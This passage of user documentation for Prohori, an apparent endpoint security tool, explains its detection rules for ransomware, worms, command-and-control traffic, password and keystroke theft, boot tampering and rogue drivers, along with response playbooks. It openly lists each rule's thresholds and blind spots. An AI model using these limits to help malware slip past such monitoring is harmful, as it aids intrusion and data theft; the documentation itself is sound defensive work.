- **Without the audit marks** (`--no-watch`, or a folder of your own with `--folder`) a program that only changes files in place is not noticed until it deletes
  or creates one. `prohori decoys list` still shows that a decoy was changed.
- **A program made against Prohori** can recognise the decoys by their content and leave them out. Then only the many deleted files give it away.
- **With PRH-RANSOM-001, what is frozen is the command,** such as `vssadmin`, a moment after its start. It is often quick enough to finish; the
  alert then is the warning to act on. The program that started it is named in the alert and runs on.
- **Backup software** may delete old copies too. Add an `allow` entry that names it (`process.parent.name`).
- **Keep a backup that is not connected to the PC.** No program can promise to stop ransomware in time. `prohori checkup` says whether Windows knows of one
  (File History, OneDrive).
- **Before the first file is lost** only Windows itself can refuse: `prohori checkup fix controlled-folder-access` switches Controlled folder access on, and
  `prohori checkup protect D:\Work` adds a folder of yours to those it keeps closed. The checkup also says when a program from a folder anybody may write to is let
  through.

## The vault

Older versions of the folders you choose, where your programs cannot reach them (step 64c, ADR-0123). Name them in the policy;
without that nothing is copied:

```yaml
vault:
  folders: ['C:\Users\me\Documents', 'C:\Users\me\Pictures']
  every: 6h          # 1h to 7d
  keep_days: 14
  max_total_gb: 5
  max_file_mb: 100
```

- **Where:** `C:\ProgramData\Prohori\vault`, which only Windows itself and administrators may open. A program that runs as you
  can neither change nor delete the copies. Equal contents are kept once, and only changed files are copied.
- **After an attack** the encrypted files are copied like any change, but they never push out the good ones: when more than half
  of at least 50 known files are gone or different, PRH-RANSOM-004 (high) is raised, and the run before stays for good.
- **Tried after every run:** the service reads 20 files back from the vault and compares them with what it copied. `prohori vault test` does it with up to 200, as
  administrator, and `prohori vault status` says how it went.
- **To get files back,** on a clean PC: in the app on Windows, **This PC**, **Files**. Or in a terminal opened as administrator: `prohori vault list`, then
  `prohori vault restore RUN --to C:\Restored`. Nothing is replaced.
- **Left out:** links, files larger than the limit, files that are open at that moment, OneDrive files that are not on this PC, and
  folders that tools rebuild (`node_modules`, `.venv`, `.git`, ...). `prohori vault status` counts the files it could not copy.
- **Disk space:** never more than `max_total_gb`, and 5 GB of the drive always stay free. When the vault is full, new versions are
  not copied and `status` says so; older ones go after `keep_days`.
- **It is no replacement for a backup.** The copies are on the same drive and not encrypted: a broken or stolen drive takes them
  along, and an attacker with administrator rights can delete them. Every administrator of the PC can read them.

## Spreading to other computers

A worm on this PC looks for the next computer (S1.1, S2.2). With Sysmon, which names the program behind each connection, three rules
see that (step 66a, ADR-0126): one program that connects to 5 computers of your network within 5 minutes (PRH-SPREAD-001,
high), one that connects to 10 ports of the same address within a minute (PRH-SPREAD-002), and one that writes a program to another
computer's shared folder or an `autorun.inf` to a drive (PRH-SPREAD-003). To cut such a program off:

```yaml
mode: enforce
playbooks:
  - id: spreading
    when: {rule: 'PRH-SPREAD-*', severity: '>=high'}
    do: [suspend_process, block_process_network]
    mode: enforce
```

- **What Windows does by itself** (looking for printers and shared folders) uses other ports or few addresses.
- **Only answered connections count.** Sysmon tells nothing of the others: in the live test it reported 0 of 20 connections that nobody
  answered. A worm that finds fewer than 5 computers, or takes its time, is missed; so is a scan of closed ports.
- **In the live test** a helper that swept ports was frozen 3.0 seconds after it began (one run).

**Computers that probe this one** (step 66b, ADR-0127) are seen in Windows Firewall's own log, without Sysmon. It has to be switched on:
`prohori checkup fix firewall-logging`. One address that tries 15 ports within 5 minutes is PRH-SPREAD-004, 20 addresses within a minute
are PRH-SPREAD-005 (both medium: the firewall refused them already). To block such an address for a while:

```yaml
mode: enforce
playbooks:
  - id: probing
    when: {rule: PRH-SPREAD-004}
    do: [block_address]
    mode: enforce
    ttl: 1h
```

- **Never blocked:** this PC's routers and DNS servers, whatever a rule or policy says, and link-local IPv6 addresses, which may be the
  router. Somebody could forge their address in a packet to have Prohori cut the PC off. When Prohori cannot tell which they are, it
  blocks nothing.
- **Behind a router** strangers of the internet do not reach the PC, so an alert usually means a device of your own network.
- **Not seen:** connections to a port that is open, since the firewall lets them through.

## Programs that take orders

Trojans and bots ask a controller for orders, and miners work for a pool (S1.2, S1.8, S1.9). With Sysmon, which names the program behind
connections and lookups, four rules see that (step 67, ADR-0128):

- **A rhythm** (PRH-C2-001, high): a program nobody vouches for, in a folder where any program may put files, that visits the same
  address at nearly equal distances. Nine visits are needed, so one that reports every minute is found after about eight minutes.
  Backups, chat and monitoring do so too, and not all of them are signed. So Prohori asks about it, also at the level `protect`.
- **A miner** (PRH-C2-002, high): started with a miner's options, or a program looks up a known pool.
- **Made-up names** (PRH-C2-003, high): 20 different names within 5 minutes that do not exist, as malware tries them when it has
  lost its controller.
- **A flood** (PRH-C2-004, medium): 200 connections to one address on the internet within a minute.

From 1.10 (ADR-0167) three more, also with Sysmon:

- **A blocklist** (PRH-C2-005, high; PRH-C2-006, medium): a program reached an address or looked up a name on one of the lists you downloaded with `prohori intel update`. High when nobody
  vouches for the program, medium for the rest, mostly your browser. The service downloads nothing itself. It reads the lists of the user who installed it, up to 40 MB together, from the
  usual place; `prohori service status -f json` names them. Without lists the two rules are silent.
- **Names a machine made up** (PRH-C2-007, high): five different ones within 10 minutes by a program nobody vouches for, whether they exist or not. Only the part of a name that somebody had to
  register is judged, by its letters. About half of the names of 10 to 14 letters drawn by chance are recognised, and 3 of 100 long words from Prohori's own source, hence five of them.

```yaml
mode: enforce
playbooks:
  - id: orders
    when: {rule: 'PRH-C2-*', severity: '>=high'}
    do: [suspend_process, block_process_network]
    mode: enforce
```

- **Signed programs are left out of the rhythm,** since nearly every honest program that reports regularly is signed. Malware
  with a stolen signature, or inside a program of Windows, is missed.
- **A connection that stays open has no rhythm,** and only answered connections are seen.
- **The list of pools is short and will age.** The lists of `prohori intel` are longer, but only as fresh as your last update.
- **The numbers above** (nine visits, 20 names, 200 connections) were tried with programs made for it on GitHub's machines, never on PCs people work with. Expect to correct one for a program of yours.
- **Lists kept in a folder of your own choice** (`--dir` of `prohori intel`) are not found by the service.

## Limits for programs

A hidden miner, or a program that hangs, uses the PC up (S1.8, S2.5). `quotas` in the policy set limits (step 68, ADR-0129). Without
them nothing is measured.

```yaml
mode: enforce
allow:
  - id: my-game
    rule: PRH-LIMIT-001
    match: {process.executable: 'C:\Games\game.exe'}
    reason: a game may use the whole PC
    owner: me
    expires: 2027-12-31
quotas:
  - {id: slow-down, process: '*', cpu_percent: 80, for: 10m, do: [lower_priority]}
  - {id: stop, process: '*', cpu_percent: 80, for: 30m, do: [suspend_process]}
```

- **`cpu_percent` is the share of the whole PC,** as Task Manager shows it, averaged over the time in `for`. A program that keeps one of
  eight processors busy uses 12 %. `memory_mb` has to be exceeded for the whole time.
- **What happens** is in the quota's own `do`, up to the policy's `mode`: in `observe` you get only the alert PRH-LIMIT-001 (medium), in
  `ask` a proposal. A playbook for PRH-LIMIT-001 comes first, if there is one.
- **`lower_priority`** lets other programs go first; it ends after 15 minutes. A frozen program stays frozen until
  `prohori respond undo ID`.
- **Games, builds, video editing and AI models** reach such limits honestly. Name them under `allow`, or name the programs you mean in
  `process` instead of `*`.
- **Each process counts for itself.** A program that spreads its work over many processes stays below.
- **Not measured:** the graphics card, the network, Docker containers, and programs of Windows on the
  [never-touch list](#the-never-touch-list).

## Saved passwords and keys

Password thieves need seconds: they read the files in which browsers keep passwords and sign-ins, send them away and end (S1.5,
S5.1). `prohori credentials watch` marks those files, so that Windows records who reads them (step 69a, ADR-0130):

- **PRH-SPY-001 (high):** a program that is not an installed browser read saved passwords or sign-ins of Chrome, Edge, Brave or Firefox,
  or Windows' saved credentials.
- **PRH-SPY-002 (medium):** a program in a folder where any program may put files read SSH or cloud keys.

```yaml
mode: enforce
playbooks:
  - id: password-thief
    when: {rule: PRH-SPY-001}
    do: [suspend_process, block_process_network]
    mode: enforce
```

- **What it changes:** the audit list of these files, and Windows' audit policy for files. `prohori credentials unwatch` puts back what was
  there. The files themselves are neither read nor changed.
- **It is seen after the first read, not before.** In the live test the reader was frozen 1.1 seconds after its start (one run). Freezing and cutting the network can keep the passwords from being sent; it cannot
  promise that. If the alert is real, change them.
- **Run it again** after you installed a browser. Only a browser's first profile is watched.
- **Backup, synchronisation and security programs** read these files too. Add an `allow` entry for yours.
- **Missed:** a thief inside the browser itself, or one that put itself into the browser's folder in your profile.

**Keys in plain files** (step 69b, ADR-0131). `prohori credentials find DIR` looks through a folder of yours and tells which files hold a
key or password, what kind it is, and whether Git keeps the file. It never shows the key, changes nothing and sends nothing. A key
that Git keeps has to be replaced, since it stays in the history. It knows the shapes of common keys
(GitHub, AWS, Google, OpenAI, Anthropic, Slack, private keys, ...) everywhere, and values beside a word such as `password` only in settings
files (`.env`, `.ini`, `.json`, ...). A password written into source code is missed.

## Camera and microphone

Windows writes down which program used the camera or microphone, and when. The service reads these notes every 5 seconds (step 70,
ADR-0132); `prohori senses` shows them. **Prohori opens neither device and records no picture, sound or key.**

- **PRH-SPY-003 (high):** a program without a trusted signature, in a folder where any program may put files, used one. Told each time.
- **PRH-SPY-004 (low):** any other program used one for the first time. Told once for each program and device; an update does not
  count as new.

```yaml
mode: enforce
playbooks:
  - id: spy
    when: {rule: PRH-SPY-003}
    do: [suspend_process]
    mode: enforce
```

- **To take the camera away from a program,** use Settings > Privacy & security. Apps from the Store have a switch each; all other
  programs share one, so Prohori cannot switch off a single one.
- **Who follows the keyboard** (from 1.10, ADR-0166). Windows reports when a program has itself called for every key, registers for the keys typed in other programs without showing a
  window, or asks for the state of the keys again and again in the background. If nobody vouches for that program, or it runs what somebody else wrote, that is PRH-SPY-007 (high). The
  reports say who and how, **never which key**. A signed keylogger, one put into another program and one in a driver are not seen this way. They are mostly given away by how they
  arrived, how they start by themselves and where they send what they have.
- **Missed:** spyware with administrator rights that goes around Windows' notes, spyware inside a program you trust, and pictures of the
  screen, for which Windows keeps no such notes.

## The network around you

Somebody in the same network can try to get between you and the internet (S5.2). The service compares every 15 seconds what Windows
knows about the network (step 71a, ADR-0133). It sends nothing and asks nobody:

- **PRH-LAN-001 (high):** your router suddenly answers from other hardware while you stayed in the same network.
- **PRH-LAN-002 (high):** a Wi-Fi you know is protected less than ever before, such as a false one of the same name without a password.
- **PRH-LAN-003 (medium):** a certificate authority was added to those your PC trusts. Whoever holds its key can pretend to be any
  website. Those that Windows itself brings along do not count.

From 1.10 (ADR-0168) also:

- **PRH-LAN-004 (low):** you joined a Wi-Fi without a password, told once for each name.
- **PRH-LAN-005 (low):** an authority that had been added is gone again. And PRH-LAN-003 names the program that added one, if Sysmon saw it.

Prohori alerts and does not cut the connection: at home a replaced router would then leave you without internet.

**Who talks to whom** (from 1.10). `prohori connections` lists by program the addresses it is connected to now, the ports it waits at, and whether it is signed. Addresses on the lists
of `prohori intel update` stand first and are marked. It reads only and sends nothing.

- **PRH-NET-004 (medium):** a program nobody vouches for begins to wait for calls from the network, or a program of Windows does that runs what somebody else wrote. The service looks every 20
  seconds; what waited at its first look is the baseline. A port that only this PC can reach does not count.
- **PRH-SPREAD-008 (medium, needs Sysmon):** another computer opened a hundred connections within two minutes to one program of this PC, and the firewall let them through.

**Names, encrypted and filtered** (from 1.10, ADR-0169). `prohori checkup fix encrypted-dns` has Windows 11 ask the servers of [Quad9](https://quad9.net), a Swiss foundation, for every network
adapter, and only encrypted. They answer nothing for names known to belong to malware and false sites, for every program of the PC. `--undo` puts back exactly what each adapter had.

- **Whom you trust changes:** Quad9 then sees which names this PC looks up, instead of your internet provider.
- **What can stop working:** names that only your router or company knows, and the sign-in page of some hotel Wi-Fis.
- **Tried at once.** If no name is found right after the change, everything is put back and the fix says that it failed.
- A program that brings its own encrypted DNS, as some browsers do, does not use it.

**What the router lets in** (from 1.10, ADR-0169). `prohori router` asks your router which doors it holds open for the internet, and to which device each leads. Any program in your network can
open such doors at most home routers without asking anybody (UPnP).

- It sends one call into your own network and questions to the router, changes nothing, and goes nowhere else.
- Doors that lead to Remote Desktop, file sharing, SSH and the like are marked.
- **Doors somebody opened by hand** in the router's settings are not in this list at most routers.

**Refusing neighbours** (step 71b, ADR-0134). An infected device at home or a stranger in a cafe tries the doors Windows keeps for file
sharing, Remote Desktop, SSH and remote administration. `prohori neighbours refuse` closes them to the local network with one firewall
rule, and `prohori neighbours allow` takes it back.

- **What still works:** everything this PC asks of others: the internet, printing, opening shared folders elsewhere, casting to a TV.
- **What stops:** others opening shared folders of this PC, and controlling it from another device of the network.
- **Only the local network is refused.** Strangers of the internet are kept out by your router and by Windows Firewall itself.
- **Without Prohori** the rule goes with `Remove-NetFirewallRule -Name Prohori-neighbours` in PowerShell, as administrator. The
  recovery script leaves it, like every setting you asked for.

Good to know about the alerts:

- **A changed DNS server** is [PRH-WIN-022](#what-starts-by-itself).
- **Not seen:** a false Wi-Fi with the right password, somebody who was between you and the router from the start, attacks on the router
  itself, and IPv6 routers.

## What the PC starts from

Malware that starts before Windows is not seen by programs inside Windows (S6.2, S6.3). It leaves traces all the same: the firmware
writes down a hash of everything it starts, and the file has to lie on the EFI partition, a small hidden part of the disk. The
service compares both 40 seconds after each start and each wake-up, and every 10 minutes (step 72a, ADR-0135). It only reads:

- **PRH-BOOT-001 (high):** the PC was started by a program that is not Windows' own.
- **PRH-BOOT-002 (high):** a program without a trusted signature was put on the EFI partition, mostly before it could run once.
- **PRH-BOOT-003 (high):** the firmware changed though its version did not, or the master key of Secure Boot was replaced.
- **PRH-BOOT-004 (low):** the firmware was updated, or a new card brought a program along.

Updates of Windows' boot programs are recognised by the copies Windows keeps of them; they and new key lists of Secure Boot are
recorded in the audit log without an alert. To be asked whether the PC should leave the network after the first two:

```yaml
version: 1
mode: ask
playbooks:
  - id: boot-chain
    when: {rule: [PRH-BOOT-001, PRH-BOOT-002]}
    do: [isolate_host]
    mode: ask
    ttl: 1h
```

- **Secure Boot, the TPM, Kernel DMA protection and memory integrity** are checked by the [security checkup](#security-checkup), once
  a day and at each start; PRH-WIN-008 and PRH-WIN-009 alert when one was switched off.
- **Needs:** a PC that starts the UEFI way; for the firmware's log also a TPM. Without them the service has nothing to compare.
- **Not seen:** what was there before Prohori, a firmware that lies about itself, the settings inside Windows' boot files (`BCD`), and
  more than 200 programs on the EFI partition.
- **With Linux beside Windows,** expect PRH-BOOT-001 or PRH-BOOT-002 after updates of its boot loader.

## New drivers

A driver runs in the core of Windows, where it can hide programs and switch protections off (S1.4). The service looks at all
drivers Windows knows a minute after each start and every 5 minutes (step 72b, ADR-0136), without the network:

- **PRH-DRV-002 (high):** a driver nobody vouches for was added, or took the place of another.
- **PRH-DRV-003 (medium):** a driver you had is now signed by somebody new to this PC.
- **PRH-DRV-004 (low):** the first driver of a maker new to this PC. Attackers bring old signed drivers with known holes, so it is worth
  knowing.

A signature in the file counts, and so does one in Windows' catalogues, where most of Windows' own drivers have theirs. Sysmon's
PRH-DRV-001 tells when a driver without a signature was loaded; these rules need no Sysmon.

- **Turn on the list of refused drivers and memory integrity** (`prohori checkup`): Windows then refuses many of these itself.
- **Missed:** a driver that was there before Prohori, one that hides itself from Windows' list, and, until the service starts again, a
  file replaced with the same size and times.
- **Prohori removes no driver.** Taking away the wrong one can keep the PC from starting.

## May I open this file?

`prohori file check FILE` (from 1.10, ADR-0170) looks into a file before you open it. It reads the bytes and nothing else: nothing is opened, run, unpacked to disk or sent.

```bash
prohori file check invoice.zip
prohori file check *.pdf letter.docx -f json
```

| Looked at | Told |
| --------- | ---- |
| The name and what the file really is | a program that calls itself a picture or document, names written to be read wrongly, an ending pushed out of sight |
| Archives: zip, tar, gzip, bzip2, xz, also in each other | programs, scripts and shortcuts inside, places that lead out of the folder, a password that keeps scanners out, archives made to blow up |
| Disk images: ISO; VHD only by its kind | the same, and files hidden from you |
| Office files, old and new, RTF | macros, programs and files put inside, fields that start something, templates fetched from elsewhere |
| PDF, OneNote | starting another program, files and scripts put inside |
| Web pages, shortcuts | pages that build a file by themselves or ask for a password; what a shortcut starts |

<!-- file-check:start -->
Generated from `results/file_check.json` by `scripts/evaluate_files.py`, over the made-up files and mails in `tests/unit/endpoint/`. Do not edit by hand.

| | Bad ones | of those told | Honest ones | of those told | Missed |
| --- | ---: | ---: | ---: | ---: | --- |
| Files | 43 | 43 | 28 | 0 | none |
| Mails | 14 | 14 | 10 | 0 | none |
<!-- file-check:end -->

The samples and the checks were made by the same person, so this shows that each kind is recognised, not how many bad files and mails of the world are. On one developer's PC, of about 1,000 pictures, texts and
web pages none was told; of 174 PDFs, 2 hold another file and are told.

- **"Nothing odd found" does not mean that a file is safe.** A document can use a hole in the program that opens it. Keep Microsoft Defender on.
- **7z, RAR and CAB archives are not looked into;** the answer says so.
- **A program is told although it may be honest,** such as the one in an archive you wanted. `prohori downloads check` says whether it is signed.

### Is this mail what it seems?

`prohori mail check FILE.eml` (from 1.10, ADR-0171) reads a saved mail. Gmail: Download message; Outlook and Thunderbird: Save as.

```bash
prohori mail check "Your invoice.eml"
```

- **Who really sent it:** the server that handed it to your mail service, and what your service noted (SPF, DKIM, DMARC). Lines further down in a mail can be made up, so only the topmost count.
- **The name shown, the links and the words,** as [`prohori url message`](#a-whole-message) judges them.
- **The attachments,** looked into like any file, without saving them.

Outlook's own format (`.msg`) is not read; the answer says how to save the mail instead. Your mail service's notes are only there if you save the mail from the mailbox it arrived in.

### Keys and passwords lying in files

`prohori secrets scan FOLDER` (from 1.10, ADR-0171) looks for what a password thief looks for first: keys of about twenty services by their shape, private keys without a passphrase, password lists
that browsers write out, and files named "passwords". It says where and what, **never the value**, and whether the folder is synced to somebody else's computer.

```bash
prohori secrets scan ~/Documents ~/Desktop
prohori secrets scan . --all        # also weaker signs, such as password = ... in settings
```

- Text files up to 5 MB and the text of Word, Excel and PowerPoint files are read. Pictures, PDF and archives are not, and files that lie only in the cloud are not fetched.
- A password on its own, without a word beside it that says so, is not recognised.

## Programs with holes attackers use

Most break-ins use a hole that has an update already. `prohori outdated` (from 1.10, ADR-0172) tells which of your programs have one that is used in real attacks now, and how to update them.

```bash
prohori outdated --update      # fetch the list first (about 20 MB, a few seconds), then compare
prohori outdated               # compare with the list fetched last
```

- **Only holes in use** are told, from the list of CISA, the American agency for this. An old version without such a hole is not told.
- **Programs without updates** are told as well, such as Office 2021 since October 2026, with what to use instead.
- **Nothing about your PC is sent.** One request asks NIST's free database for all holes in use, about 1,900; the comparing happens here.
- **About forty common programs are known** by the name they show in Windows' list. The answer says how many of yours were compared.
- **Not covered:** Windows itself (Windows Update), programs from the Microsoft Store (they update themselves), programs without an installer, and drivers.

This product uses the NVD API but is not endorsed or certified by the NVD.

## Known passwords

Attackers try the passwords of earlier break-ins first. `prohori password check` (from 1.10, ADR-0173) says whether one is weak, and with `--online` whether it is among more than a billion known ones.

```bash
prohori password check                                # asks for one, without showing it
prohori password check --online
prohori password check --online --list passwords.csv  # a list your browser wrote out
```

- **The password never leaves the PC.** The first 5 of the 40 characters of its SHA-1 fingerprint go to `api.pwnedpasswords.com`, the free service of Have I Been Pwned. It answers with all endings it knows for
  them, several hundred, and the comparing happens here. Tests prove that nothing else is sent.
- **It cannot be given on the command line,** where it would stay in the history and be seen by other programs.
- **With a list** it tells for each site whether its password is weak, known or used more than once. Delete the list afterwards; it holds every password openly.

## Files you watch

Name files and folders in the policy, and the service tells when anything in them changes (from 1.10, ADR-0173): PRH-FILE-001, medium.

```yaml
watch:
  - 'C:\Users\me\Documents\Contracts'
  - 'D:\Website\settings.php'
```

- Every minute it compares size and time, and the content where these differ. A file that is only touched is not told. A change while the PC was off is told at the next start.
- The program is named if Sysmon saw it write a file of the kinds it logs, or delete one.
- At most 50 paths with 2,000 files each. Of files over 64 MB only size and time are compared.
- For keeping older versions there is [the vault](#the-vault).

## Programs on sticks and disk images

From 1.10 (ADR-0165) the service knows which drive letters are sticks, cards, USB disks and mounted images (`.iso`, `.vhd`):

- **PRH-SPREAD-006** (medium): a program without a trusted signature was started from one, or a script there was started with a program of Windows. The signed installer of a printer is not told.
- **PRH-SPREAD-007** (high, needs Sysmon): a program without a trusted signature, or a script, puts programs or shortcuts onto a stick. What you copy in Explorer or in a terminal is not told.
- Images that were mounted when the service started belong to the PC and are not told, such as a drive for developers that Windows keeps in a file.
- **Not tried with a real stick:** GitHub's machines have none. The live test uses a mounted image; sticks are tested with made-up drives.

## What is plugged in

A stick can pretend to be a keyboard and type commands (S6.1), and a card in a Thunderbolt socket can read the memory (S6.3). The
service looks about every second at what is plugged in (step 73a, ADR-0137):

- **PRH-DEV-001 (medium):** a keyboard this PC has never seen was plugged in while it was running.
- **PRH-DEV-002 (high):** a card was added while the screen was locked.
- **PRH-DEV-003 (low):** any other new disk, USB network card or card, and a keyboard that was added while the PC was off.

A device is known by its maker and product. It is told once and then belongs to the PC, in every socket. All that is there when the
service looks for the first time is known, so the keyboard you sign in with is never told. To lock the screen for a new keyboard:

```yaml
version: 1
mode: enforce
playbooks:
  - id: new-keyboard
    when: {rule: PRH-DEV-001}
    do: [lock_screen]
    mode: enforce
```

What the stick types then lands in the lock screen. You sign in as usual, with the new keyboard too: from then on it is known.
Prohori blocks no keyboard.

- **The first second is not covered:** what is typed before the lock reaches your programs.
- **Missed:** a stick that claims to be the same model as a keyboard you already use, and devices whose maker and product Windows does
  not name.
- **Not told:** virtual keyboards of remote sessions, mice, cameras, printers and phones.

**When you leave the PC** (S6.4): `prohori checkup` tells whether Windows asks for the sign-in after sleep (ADR-0138). A sleeping PC
keeps in its memory what you had open. When you travel, hibernate it or shut it down, and turn on drive encryption. After each
wake-up the service looks again at [what the PC starts from](#what-the-pc-starts-from).

## Programs nobody vouches for

The service judges each program the first time it starts from a place (step 63b, ADR-0120), without asking anybody over the
network. Points are added up; five or more make it untrusted:

| What speaks against it | Points |
| ---------------------- | -----: |
| No signature that Windows trusts | 3 |
| It lies where any program may put files (`AppData`, `Temp`, `ProgramData`, ...) | 2 |
| Windows marked it as downloaded | 2 |
| It has the name of one of Windows' own programs, but lies elsewhere | 4 |

An untrusted program is PRH-WIN-019 (low), one alert for each program and place; a downloaded one stays
[PRH-WIN-018](#downloaded-programs). One that pretends to be a part of Windows is PRH-WIN-020 (high).

**Freeze it, then decide** (`quarantine_untrusted`):

```yaml
mode: enforce
playbooks:
  - id: quarantine-untrusted
    when: {rule: [PRH-WIN-019, PRH-WIN-020]}
    do: [suspend_process]
    mode: enforce
```

- **To let it run:** `prohori respond undo ID`. It is not asked about again at that place.
- **To set it aside:** `prohori help-me`, the unknown program. After your yes the file goes to the quarantine;
  `prohori respond undo ID` puts it back.
- **If you develop software,** leave PRH-WIN-019 out of the playbook: everything you build is unsigned.
- **Limits:** a program that replaces a known one at the same place is not judged again. Programs in `C:\Windows` and
  `C:\Program Files` are not looked at, since only an administrator can put them there. Names on the
  [never-touch list](#the-never-touch-list), such as `svchost.exe`, are alerted and not frozen.

## Has my PC been hacked?

`prohori check-pc` looks back over what Windows recorded by itself, without anything installed beforehand (step 60a,
ADR-0111), and gives one of three answers: signs of an attack, things worth a look, or nothing suspicious.

```bash
prohori check-pc              # the last 30 days; use an administrator prompt to include the security log
prohori check-pc --days 90
prohori check-pc -l bn        # in Bangla
prohori check-pc -o answer.html --bundle for-my-helper.zip
```

```text
Nothing certain, but there are things worth a look.

Worth a look
  - Microsoft Defender found malware on this PC (2 times, between 18 December 2026 and 19 December 2026)
      Example:Test/File
      Defender normally removes what it finds. Open Windows Security > Virus & threat protection > Protection history, ...

How far back this looks (30 days were asked for)
  Sysmon: not on this PC
  Security: not read: needs administrator rights
  Windows Defender: back to 23 November 2026
  System: back to 23 November 2026
```

| Answer | From |
| ------ | ---- |
| Signs of an attack | A sign-in that succeeded after many wrong passwords from one place; a program reading Windows' password store (needs Sysmon) |
| Worth a look | Many wrong passwords, new administrators, an emptied security log, Defender detections, Defender turned off, services running from odd places; scripts that fetch and run something, hide their text or switch protection off; tasks that lived for minutes only; commands bound to an event of Windows (WMI); sessions through Remote Desktop from another machine; with Sysmon or process logging also hidden commands and Office starting a shell |

- **"Nothing suspicious" does not prove that a PC is clean.** Attackers can empty logs, Windows overwrites old records,
  and it does not record everything. The answer always says how far back each log went.
- **Honest causes are named,** and only what ordinary use hardly ever causes is called a sign of an attack.
- **Four more logs since 1.10** (ADR-0163): PowerShell (also version 7), Task Scheduler, WMI and Remote Desktop. The one of the Task Scheduler is switched off on
  most PCs, and the answer says so.
- It only reads, and nothing leaves your PC. On a development PC it took about 3 seconds without administrator rights.

**In Bangla, and for a helper** (step 60c, ADR-0113). `-l bn` gives the answer in Bangla; names of menus and programs stay
as Windows writes them. `-o` saves it as a page that needs no internet. `--bundle` makes a ZIP file for somebody who
helps you: the report in both languages, the same as JSON, and only the Windows records behind the findings.

- Recognised passwords and keys are replaced. **Names of accounts, computers and files, commands and network addresses stay in
  the bundle,** since a helper needs them. Look at the report first, and give the file only to somebody you trust.
- Nothing is sent anywhere, and a file that exists is never replaced.

**The places where attackers hide** (step 60b, ADR-0112) are looked at too, as they are now:

| Place | Worth a look |
| ----- | ------------ |
| Run keys, Startup folders, scheduled tasks, services | A script or hidden command that starts by itself; a program without a trusted signature in a folder where any program may write |
| Sign-in programs (`Winlogon`), programs put in front of others (`Debugger`) | Anything but what Windows sets |
| Remote Desktop | It is on |
| Hosts file | A well-known site is sent to another address, or Windows' and Defender's updates are sent nowhere |
| Microsoft Defender | Folders, programs or file types it was told to ignore (needs an administrator prompt) |

None of these is called a sign of an attack, since each has honest causes. On a development PC with 435 programs that start by
themselves, none was worth a look. `AppInit_DLLs`, WMI subscriptions and the administrators are looked at since 1.9. What a shortcut in the Startup folder
starts and drivers are not. Browser start pages and proxies are watched for changes by the service ([what starts by itself](#what-starts-by-itself)), and not
judged here.

**On Linux** (step 91c, ADR-0181) the same command reads the journal of systemd, or `/var/log/auth.log` and its older parts when the journal does not go back far enough, and the places of
[what starts by itself](#what-starts-by-itself-on-linux). Run it with `sudo` to see everything; without, it says which places it saw in part.

| What it finds | Answer |
| ------------- | ------ |
| A sign-in over SSH after many wrong passwords from the same place; a library loaded into every program | Signs of an attack |
| Many wrong passwords over SSH; sign-ins over SSH from other computers; something that hides or that others can change starts by itself; keys to sign in with; more administrators than root and one more; a known site sent elsewhere by the hosts file | Worth a look |

Only entries that the journal itself marks as root's count: any program can write under the name of `sshd`. Sign-ins at the PC itself, other logs, and distributions that write neither a journal nor `auth.log` or `secure` are not read.

## I think I've been hacked

`prohori help-me` is for the moment when something went wrong (step 61a, ADR-0114). It asks what happened, then says what to do
now, what to do then, and whom to call.

```bash
prohori help-me                              # asks
prohori help-me scam -l bn                   # a situation, in Bangla
prohori help-me ransomware -o plan.html      # also as a page to print or keep
prohori help-me scam --bundle proof.zip      # looks at this PC, and saves a file for the bank or the police
```

```text
Do this now
  1. End the call, and close the window
     You owe them no explanation. Never call a number that a pop-up shows. If a page does not close, press Alt+F4, ... [1][2]
  2. If they got into this PC: take it off the internet
     Pull out the network cable, or turn on Airplane mode (click the network icon next to the clock). ... [2]
```

| Situation | For |
| --------- | --- |
| `scam` | A caller, message or pop-up tricked you, or a stranger used your PC |
| `ransomware` | Files do not open, and a note asks for money |
| `account` | Somebody got into your e-mail, social media, bank or other account |
| `program` | A program or pop-up you do not know |
| `lost` | A lost or stolen laptop |
| `unsure` | Something is strange |

- **The plan comes first,** before Prohori looks at the PC, because the first step may be to pull the plug. It needs no
  internet.
- **Every step names public guidance:** CISA, the NCSC of the United Kingdom and of Switzerland, Traficom, No More Ransom,
  Microsoft, BGD e-GOV CIRT and the CID of Bangladesh. The plan says when its sources and telephone numbers
  were last checked, and a weekly job checks that the pages still exist.
- **Looking at the PC** (`--look`, or yes to the question) is what [`check-pc`](#has-my-pc-been-hacked) does, plus known
  remote-access programs that run or start by themselves, programs without a trusted signature
  running from folders where any program may write, and protections that are off. It only reads. A remote-access program under
  another name is missed, and one that is found may well be yours or your company's.
- **Acting** (step 61b, ADR-0115). For a scam call, ransomware or an unknown program, and only when the Prohori service runs,
  it asks one question at a time:

  | Offer | What the service does | Ends |
  | ----- | --------------------- | ---- |
  | Cut this PC off the network | Blocks all traffic but the PC's own in Windows' firewall | By itself after one hour |
  | Freeze a remote-access program | Stops its processes where they are | When you take it back, or the PC restarts |
  | Set an unknown program aside | Freezes it and moves its file to the quarantine | When you take it back |

  Each needs your yes and Windows' administrator prompt, is written to the audit log with its undo first, and is taken back
  with `prohori respond undo ID`, which Prohori shows. Scripts and AI agents cannot answer the questions. Without the service
  it says how to do the same by hand.
- **Limits of acting.** Pulling the cable is surer: another program with administrator rights could remove the firewall
  rules, and a connection that is already open may last a little longer. A program can start again after a freeze is taken
  back or the PC restarts, so remove it. The cut-off was tested on a fake machine and its address ranges on real Windows, but
  not a whole PC being cut off.
- **The bundle** adds the plan and questions to fill in to the bundle of `check-pc`; the same warning holds for what is in it.
- **On a Linux PC** the steps that name Windows' menus say what to do there instead, from public pages of Ubuntu, Debian and Red Hat. It looks for programs that run from a temporary folder or from memory only, and for
  remote-access programs known on Linux, among them VNC servers, xrdp and the desktops' own.
- For Bangladesh it names six places to call, for seven other countries one each (read on the official pages on 2026-12-25). The Bangla text was not yet reviewed by a second reader.
- If you are in doubt, ask a professional or somebody you trust. This is general advice, and cannot know your case.

## One story

An attack raises several alerts: a document starts a shell, the shell puts a program somewhere and makes it start by itself, and the
program calls home. The service joins them into one story (step 74a, ADR-0139), and `prohori story show story-1` tells it: what started
it, the alerts in order, what was touched, and what Prohori did.

- **Together belongs** what happens in one tree of processes with no more than 2 hours between two alerts, and what runs, or is given, a
  file the story wrote within the last 7 days. So a program that starts at the next sign-in leads back to what put it there.
- **A tree ends at the programs that start everything,** such as the desktop, Windows' service manager, browsers and the terminal.
  Otherwise all you open would be one story.
- **Touched** are the programs, files, registry values and connections the sensors report. Without Sysmon, files, registry and most
  connections are missing. Reading a file is not listed.
